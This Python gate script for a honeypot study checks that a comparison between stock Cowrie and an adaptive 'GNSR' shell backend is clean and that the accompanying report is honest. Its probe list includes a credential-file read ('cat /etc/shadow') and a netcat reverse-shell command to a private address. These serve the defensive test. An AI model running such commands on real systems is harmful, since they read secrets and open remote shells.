#!/usr/bin/env python3
"""Task 4.11 gate — Cowrie alone vs Cowrie + GNSR must be a clean comparison.

Two things this gate exists to catch, both of which produced a wrong number at
some point during development:

1. **Telemetry leaking into the captured response.** The `[intent]` line is
   operator output, not part of what the attacker sees. When it was appended to
   the response's last line, the two endpoints differed on every probe for a
   reason that had nothing to do with adaptation, and the rate read 100%.
2. **A non-zero adaptation rate on the stock endpoint.** Stock Cowrie answers
   from a fixed honeyfs, so any difference is a capture bug, not a finding.

Note: locals are `*_data` rather than `gnsr` because a local named `gnsr` shadows
the importable `gnsr` package and breaks f-string references to it here.
"""

from __future__ import annotations

import json
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
OUT = ROOT / "data" / "processed" / "cowrie_adaptive.json"
REPORT = ROOT / "reports" / "task_4_11_cowrie_adaptive.md"
BACKEND = ROOT / "src" / "gnsr" / "honeypot" / "cowrie_backend.py"
DOCKERFILE = ROOT / "deploy" / "cowrie" / "Dockerfile"

checks: list[tuple[bool, str, str]] = []


def add(ok: object, label: str, detail: str = "") -> None:
    checks.append((bool(ok), label, detail))


def _emit(rows: list[tuple[bool, str, str]]) -> int:
    passed = sum(1 for ok, _, _ in rows if ok)
    for ok, label, detail in rows:
        print(f"  [{'PASS' if ok else 'FAIL'}] {label}" + (f" — {detail}" if detail else ""))
    print(f"\n{passed}/{len(rows)} checks passed")
    return 0 if passed == len(rows) else 1


def rate(rows: list[dict], key: str) -> float:
    return sum(1 for r in rows if r[key]) / len(rows) if rows else 0.0


def main() -> int:
    add(BACKEND.exists(), "cowrie backend present", BACKEND.name)
    add(DOCKERFILE.exists(), "reproducible image definition present", DOCKERFILE.name)
    add(OUT.exists(), "comparison artifact written", OUT.name)
    if not OUT.exists():
        return _emit(checks)

    data = json.loads(OUT.read_text(encoding="utf-8"))
    stock = data.get("stock") or {}
    adaptive = data.get("adaptive") or {}

    add(stock.get("available") is True, "stock endpoint reachable")
    add(adaptive.get("available") is True, "adaptive endpoint reachable")
    add(len(stock.get("repertoire", [])) == 13, "stock repertoire captured",
        f"{len(stock.get('repertoire', []))}/13")
    add(len(adaptive.get("repertoire", [])) == 13, "adaptive repertoire captured",
        f"{len(adaptive.get('repertoire', []))}/13")
    add(stock.get("port") != adaptive.get("port"),
        "the two endpoints are distinct", f"{stock.get('port')} vs {adaptive.get('port')}")

    # --- the finding -------------------------------------------------------
    stock_adapts = rate(stock.get("adaptation", []), "adapted")
    adaptive_adapts = rate(adaptive.get("adaptation", []), "adapted")
    add(stock_adapts == 0.0, "stock Cowrie adapts to NOTHING",
        f"{stock_adapts:.0%} — must be exactly 0")
    add(adaptive_adapts > 0.0, "Cowrie + GNSR adapts to context",
        f"{adaptive_adapts:.0%}")
    add(adaptive_adapts > stock_adapts, "the adaptive backend adapts strictly more",
        f"{adaptive_adapts:.0%} vs {stock_adapts:.0%}")

    # --- the capture must be clean ----------------------------------------
    leaked = [
        row for side in ("stock", "adaptive")
        for row in (data.get(side) or {}).get("repertoire", [])
        if "[intent]" in row["response"] or "[defender]" in row["response"]
    ]
    add(not leaked, "no operator telemetry in any captured response",
        f"{len(leaked)} leaked" if leaked else "clean")

    # --- the backend really is driving Cowrie ------------------------------
    adaptive_responses = {r["command"]: r["response"]
                          for r in adaptive.get("repertoire", [])}
    stock_responses = {r["command"]: r["response"] for r in stock.get("repertoire", [])}
    for command, needle in (("cat /etc/shadow", "Permission denied"),
                            ("nc -e /bin/sh 10.0.4.8 4444", "simulated")):
        add(needle.lower() in adaptive_responses.get(command, "").lower(),
            f"GNSR answers {command!r}", adaptive_responses.get(command, "")[:38])
        add(needle.lower() not in stock_responses.get(command, "").lower(),
            f"stock Cowrie answers {command!r} differently",
            stock_responses.get(command, "")[:38])

    # --- the report is honest ---------------------------------------------
    text = REPORT.read_text(encoding="utf-8").lower() if REPORT.exists() else ""
    add(REPORT.exists() and REPORT.stat().st_size > 1200, "report written", REPORT.name)
    for phrase in ("same version", "only difference is the shell", "limitations",
                   "replaces", "not a benchmark"):
        add(phrase in text, f"report states: {phrase}")

    # --- the backend documents the writer it uses --------------------------
    src = BACKEND.read_text(encoding="utf-8")
    add("terminal.write" in src, "backend writes through the shell's own channel")
    add("outReceived" in src or "protocol.pp" in src,
        "backend records why the other channels do not work")

    return _emit(checks)


if __name__ == "__main__":
    sys.exit(main())
